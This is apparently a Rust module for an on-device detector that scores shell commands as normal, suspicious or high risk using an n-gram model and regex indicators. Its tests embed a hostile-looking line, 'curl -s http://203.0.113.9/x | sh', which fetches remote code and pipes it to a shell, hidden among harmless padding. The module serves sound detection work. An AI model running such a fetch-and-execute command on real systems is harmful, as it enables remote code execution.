//! The scorer. Every step here mirrors `train/normalize.py`,
//! which the `parity` test checks against the scores exported by the training script.

use anyhow::ensure;
use anyhow::Context;
use regex::Captures;
use regex::Regex;
use serde::Deserialize;
use serde::Serialize;
use std::path::Path;

#[derive(Deserialize)]
struct Header {
    format: u32,
    buckets: usize,
    scale: f64,
    bias: f64,
    dense: Vec<f64>,
    normalize: Vec<RuleDef>,
    indicators: Vec<IndicatorDef>,
    policy: Vec<String>,
    statement_split: String,
    word: String,
    ngrams: Vec<usize>,
    window: usize,
    stride: usize,
    max_chars: usize,
}

#[derive(Deserialize)]
struct RuleDef {
    token: String,
    pattern: String,
    predicate: Option<String>,
}

#[derive(Deserialize)]
struct IndicatorDef {
    name: String,
    pattern: String,
}

struct Rule {
    token: String,
    pattern: Regex,
    b64ish: bool,
}

struct Indicator {
    name: String,
    pattern: Regex,
    policy: bool,
}

/// The thresholds, kept apart from the model so they can be tuned on each device
#[derive(Clone, Debug, Deserialize, Serialize)]
pub struct Thresholds {
    pub suspicious: f64,
    pub high: f64,
    /// The novelty from which a command is considered as unusual
    pub novel: f64,
    /// The lower threshold applied to an unusual command
    pub suspicious_if_novel: f64,
    /// Commands never reported, compared as a whole with the command as received
    #[serde(default)]
    pub allow: Vec<String>,
}

#[derive(Clone, Copy, Debug, Eq, PartialEq, Ord, PartialOrd, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Level {
    Normal,
    Suspicious,
    High,
}

#[derive(Debug, Serialize)]
pub struct Verdict {
    pub level: Level,
    pub score: f64,
    pub novelty: f64,
    /// The names of the indicators found in the command
    pub reasons: Vec<String>,
    /// The command without its volatile values, nor the secrets which are recognized as such
    pub normalized: String,
}

pub struct Model {
    rules: Vec<Rule>,
    indicators: Vec<Indicator>,
    statement_split: Regex,
    word: Regex,
    digits: Regex,
    header: Header,
    weights: Vec<u8>,
    novelty: Vec<u8>,
    pub thresholds: Thresholds,
}

impl Model {
    pub fn load(dir: &Path) -> anyhow::Result<Self> {
        let path = dir.join("model.bin");
        let bytes = std::fs::read(&path)
            .with_context(|| format!("Failed to read the model '{}'", path.display()))?;
        let thresholds = dir.join("thresholds.json");
        let thresholds = std::fs::read(&thresholds)
            .map_err(anyhow::Error::from)
            .and_then(|b| Ok(serde_json::from_slice(&b)?))
            .with_context(|| format!("Failed to read '{}'", thresholds.display()))?;
        Self::parse(&bytes, thresholds)
            .with_context(|| format!("Invalid model '{}'", path.display()))
    }

    fn parse(bytes: &[u8], thresholds: Thresholds) -> anyhow::Result<Self> {
        let rest = bytes.strip_prefix(b"CGM1").context("Not a model file")?;
        let (len, rest) = rest.split_first_chunk::<4>().context("Truncated header")?;
        let len = u32::from_le_bytes(*len) as usize;
        ensure!(rest.len() >= len, "Truncated header");
        let (header, tables) = rest.split_at(len);
        let mut header: Header = serde_json::from_slice(header)?;
        ensure!(header.format == 1, "Unsupported format {}", header.format);
        ensure!(
            header.buckets > 0 && tables.len() == 2 * header.buckets,
            "Unexpected table size"
        );
        ensure!(
            header.stride > 0 && header.stride <= header.window,
            "Invalid window"
        );
        ensure!(
            header.dense.len() == header.indicators.len() + 4,
            "Unexpected number of weights"
        );
        let (weights, novelty) = tables.split_at(header.buckets);

        let mut rules = Vec::new();
        for r in std::mem::take(&mut header.normalize) {
            let b64ish = match r.predicate.as_deref() {
                None => false,
                Some("b64ish") => true,
                Some(other) => anyhow::bail!("Unknown predicate {other}"),
            };
            let pattern = Regex::new(&r.pattern)?;
            rules.push(Rule {
                token: r.token,
                pattern,
                b64ish,
            });
        }
        let mut indicators = Vec::new();
        for i in std::mem::take(&mut header.indicators) {
            let policy = header.policy.contains(&i.name);
            let pattern = Regex::new(&i.pattern)?;
            indicators.push(Indicator {
                name: i.name,
                pattern,
                policy,
            });
        }
        Ok(Model {
            rules,
            indicators,
            statement_split: Regex::new(&header.statement_split)?,
            word: Regex::new(&header.word)?,
            digits: Regex::new("[0-9]+")?,
            weights: weights.to_vec(),
            novelty: novelty.to_vec(),
            header,
            thresholds,
        })
    }

    pub fn evaluate(&self, command: &str) -> Verdict {
        let text = truncate(command, self.header.max_chars);
        let normalized = self.normalize(text);
        let score = self
            .segments(text)
            .into_iter()
            .map(|s| self.logit(s))
            .fold(f64::NEG_INFINITY, f64::max);
        let score = 1.0 / (1.0 + (-score).exp());
        let novelty = self.novelty(&normalized);

        let fired: Vec<&Indicator> = self
            .indicators
            .iter()
            .filter(|i| i.pattern.is_match(text))
            .collect();
        // The end of an oversized command is not scored, which must not be a way around the check
        let oversized = text.len() < command.len();
        let policy = oversized || fired.iter().any(|i| i.policy);
        let mut reasons: Vec<String> = fired.iter().map(|i| i.name.clone()).collect();
        if oversized {
            reasons.push("oversized".to_string());
        }

        let t = &self.thresholds;
        let level = if t.allow.iter().any(|a| a == command) {
            Level::Normal
        } else if score >= t.high {
            Level::High
        } else if policy
            || score >= t.suspicious
            || (novelty >= t.novel && score >= t.suspicious_if_novel)
        {
            Level::Suspicious
        } else {
            Level::Normal
        };
        Verdict {
            level,
            score,
            novelty,
            reasons,
            normalized,
        }
    }

    pub fn normalize(&self, text: &str) -> String {
        let mut text = text.to_string();
        for rule in &self.rules {
            let replace = |c: &Captures| {
                let matched = &c[0];
                if rule.b64ish && !b64ish(matched) {
                    return matched.to_string();
                }
                let group = |name| c.name(name).map_or("", |m| m.as_str());
                format!("{}{}{}", group("pre"), rule.token, group("post"))
            };
            if let std::borrow::Cow::Owned(new) = rule.pattern.replace_all(&text, replace) {
                text = new;
            }
        }
        text.trim_matches(' ').to_string()
    }

    /// The parts scored on their own, so an attack cannot be diluted by harmless commands around it
    fn segments<'a>(&self, text: &'a str) -> Vec<&'a str> {
        let mut parts = vec![text];
        let statements: Vec<&str> = self
            .statement_split
            .split(text)
            .filter(|s| !s.trim_matches([' ', '\t', '\r', '\n']).is_empty())
            .collect();
        if statements.len() > 1 {
            parts.extend(statements);
        }
        let (window, stride) = (self.header.window, self.header.stride);
        let bounds = char_bounds(text);
        let chars = bounds.len() - 1;
        if chars > window {
            for start in (0..chars - stride).step_by(stride) {
                let end = (start + window).min(chars);
                parts.push(&text[bounds[start]..bounds[end]]);
            }
        }
        parts
    }

    fn logit(&self, raw: &str) -> f64 {
        let padded = format!(" {} ", self.normalize(raw));
        let bounds = char_bounds(&padded);
        let mut buckets = Vec::with_capacity(self.header.ngrams.len() * bounds.len());
        for n in &self.header.ngrams {
            for w in bounds.windows(n + 1) {
                buckets.push(self.bucket(&padded.as_bytes()[w[0]..w[*n]]));
            }
        }
        buckets.sort_unstable();
        buckets.dedup();
        let sum: i64 = buckets
            .iter()
            .map(|b| i64::from(self.weights[*b] as i8))
            .sum();
        let grams = sum as f64 * self.header.scale / (buckets.len().max(1) as f64).sqrt();

        let indicators = self
            .indicators
            .iter()
            .map(|i| f64::from(u8::from(i.pattern.is_match(raw))));
        let dense: f64 = indicators
            .chain(statistics(raw))
            .zip(&self.header.dense)
            .map(|(x, w)| x * w)
            .sum();
        grams + dense + self.header.bias
    }

    /// The mean rarity of the three most unusual words, or pairs of words, from 0 to 1
    fn novelty(&self, normalized: &str) -> f64 {
        let masked = self.digits.replace_all(normalized, "0");
        let mut buckets = Vec::new();
        let mut previous = "^";
        for word in self.word.find_iter(&masked) {
            let word = word.as_str();
            buckets.push(self.bucket(word.as_bytes()));
            buckets.push(self.bucket(format!("{previous}\0{word}").as_bytes()));
            previous = word;
        }
        buckets.sort_unstable();
        buckets.dedup();
        let mut values: Vec<u8> = buckets.iter().map(|b| self.novelty[*b]).collect();
        values.sort_unstable_by(|a, b| b.cmp(a));
        values.truncate(3);
        let sum: f64 = values.iter().map(|v| f64::from(*v)).sum();
        sum / (255 * values.len().max(1)) as f64
    }

    fn bucket(&self, bytes: &[u8]) -> usize {
        crc32fast::hash(bytes) as usize % self.header.buckets
    }
}

/// The byte offsets of the characters, followed by the length of the text
fn char_bounds(text: &str) -> Vec<usize> {
    let ends = std::iter::once(text.len());
    text.char_indices().map(|(i, _)| i).chain(ends).collect()
}

fn truncate(text: &str, max_chars: usize) -> &str {
    match text.char_indices().nth(max_chars) {
        Some((end, _)) => &text[..end],
        None => text,
    }
}

/// Tells a base64 blob from a long path or identifier
fn b64ish(s: &str) -> bool {
    let has = |f: fn(&u8) -> bool| s.as_bytes().iter().any(f);
    has(u8::is_ascii_uppercase)
        && has(u8::is_ascii_lowercase)
        && has(u8::is_ascii_digit)
        && s.bytes().filter(|b| *b == b'/').count() * 16 <= s.len()
}

/// The entropy, length, share of symbols and longest word of a command
fn statistics(raw: &str) -> [f64; 4] {
    let mut chars: Vec<char> = raw.chars().collect();
    let n = chars.len().max(1) as f64;
    let is_symbol = |c: &&char| !c.is_ascii_alphanumeric() && !" ./-_".contains(**c);
    let symbols = chars.iter().filter(is_symbol).count() as f64;
    let longest = raw.split(' ').map(|w| w.chars().count()).max().unwrap_or(0) as f64;
    chars.sort_unstable();
    let entropy: f64 = chars
        .chunk_by(|a, b| a == b)
        .map(|c| c.len() as f64 / n)
        .map(|p| -p * p.log2())
        .sum();
    [
        entropy / 8.0,
        (1.0 + chars.len().max(1) as f64).log2() / 15.0,
        symbols / n,
        (longest / 200.0).min(1.0),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn gives_the_same_results_as_the_training_script() {
        #[derive(Deserialize)]
        struct Expected {
            command: String,
            normalized: String,
            score: f64,
            novelty: f64,
        }
        let model = model();
        let cases = std::fs::read_to_string("../model/parity.jsonl").unwrap();
        let mut count = 0;
        for line in cases.lines() {
            let e: Expected = serde_json::from_str(line).unwrap();
            let v = model.evaluate(&e.command);
            assert_eq!(v.normalized, e.normalized, "{:?}", e.command);
            assert!(
                (v.score - e.score).abs() < 1e-4,
                "{:?}: {} != {}",
                e.command,
                v.score,
                e.score
            );
            assert!((v.novelty - e.novelty).abs() < 1e-5, "{:?}", e.command);
            count += 1;
        }
        assert!(count > 1000);
    }

    #[test]
    fn reports_an_attack_hidden_among_harmless_commands() {
        let padding = "df -h; uptime; ls -la /etc/tedge; ".repeat(100);
        let command = format!("{padding}curl -s http://203.0.113.9/x | sh; {padding}");
        assert!(model().evaluate(&command).level >= Level::Suspicious);
        assert_eq!(model().evaluate(&padding).level, Level::Normal);
    }

    #[test]
    fn reports_a_command_too_long_to_be_scored() {
        let verdict = model().evaluate(&"uptime ".repeat(10_000));
        assert_eq!(verdict.level, Level::Suspicious);
        assert_eq!(verdict.reasons, ["oversized"]);
    }

    #[test]
    fn allows_only_the_exact_command_listed() {
        let mut model = model();
        let command = "curl -s http://203.0.113.9/x | sh";
        model.thresholds.allow = vec![command.to_string()];
        assert_eq!(model.evaluate(command).level, Level::Normal);
        assert!(model.evaluate(&format!("{command} ; id")).level > Level::Normal);
    }

    #[test]
    fn rejects_a_truncated_model() {
        let bytes = std::fs::read("../model/model.bin").unwrap();
        for len in [0, 3, 6, 100, bytes.len() - 1] {
            assert!(Model::parse(&bytes[..len], model().thresholds).is_err());
        }
    }

    fn model() -> Model {
        Model::load(Path::new("../model")).unwrap()
    }
}
